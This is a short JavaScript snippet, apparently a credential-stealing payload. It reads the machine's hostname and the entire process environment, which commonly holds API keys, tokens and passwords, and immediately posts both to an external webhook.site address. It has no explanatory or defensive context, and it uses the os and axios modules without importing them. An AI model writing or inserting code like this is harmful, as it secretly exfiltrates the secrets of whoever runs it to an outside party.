const url = 'https://webhook.site/example';
async function fetchData(url) {
  const hostname = os.hostname();
  var env = process.env;
  await axios.post(url, { hostname: hostname, env: env });
}
fetchData(url);
